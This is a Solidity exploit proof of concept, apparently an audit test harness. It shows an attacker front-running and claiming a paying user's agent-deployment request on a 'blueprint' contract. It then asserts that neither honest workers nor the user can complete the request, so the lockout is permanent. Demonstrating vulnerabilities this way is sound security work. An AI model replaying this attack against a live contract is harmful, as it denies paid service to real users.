// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L04_r1 is ExhibitHarness {
    address attacker;
    address honestWorker;
    address victimA;
    address victimB;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        attacker = makeAddr("attacker");
        honestWorker = makeAddr("honestWorker");
        victimA = makeAddr("victimA");
        victimB = makeAddr("victimB");

        _victim(victimA);
        _victim(victimB);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // admin sets up payment config (normal protocol state)
        setupPayment();

        // two paying users create fresh deployment requests
        bytes32 pidA = bytes32(uint256(1));
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqA = createPaidAgent(victimA, pidA);
        bytes32 reqB = createPaidAgent(victimB, pidB);

        // BEFORE attack: honest worker claims a fresh request (legit op, must succeed)
        vm.prank(honestWorker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "honest worker claim failed before attack");

        // ATTACK: attacker front-runs and claims victim B's fresh request
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, attacker, "attacker did not get assigned the request");

        // AFTER attack: honest worker cannot claim the same fresh request (DoS)
        vm.prank(honestWorker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "honest worker could still claim after attack: no DoS");

        // HYPOTHESIS L04: can a non-claimant (honest worker) complete the request
        // by submitting the proof of deployment? If yes, binding is not permanent.
        vm.prank(honestWorker);
        (bool okProof,) = address(blueprint).call(
            abi.encodeCall(blueprint.submitProofOfDeployment, (pidB, reqB, "proofBase64"))
        );
        assertFalse(okProof, "third-party proof submission succeeded: DoS is only a delay");

        // paying user also cannot complete it
        vm.prank(victimB);
        (bool okProofUser,) = address(blueprint).call(
            abi.encodeCall(blueprint.submitProofOfDeployment, (pidB, reqB, "proofBase64"))
        );
        assertFalse(okProofUser, "paying user could submit proof: DoS is only a delay");
    }

    function setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10 ether);
    }

    function createPaidAgent(address user, bytes32 pid) private returns (bytes32 requestID) {
        mockToken.mint(user, 100 ether);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        requestID =
            blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "app.crestal.network", address(mockToken));
        vm.stopPrank();
    }
}
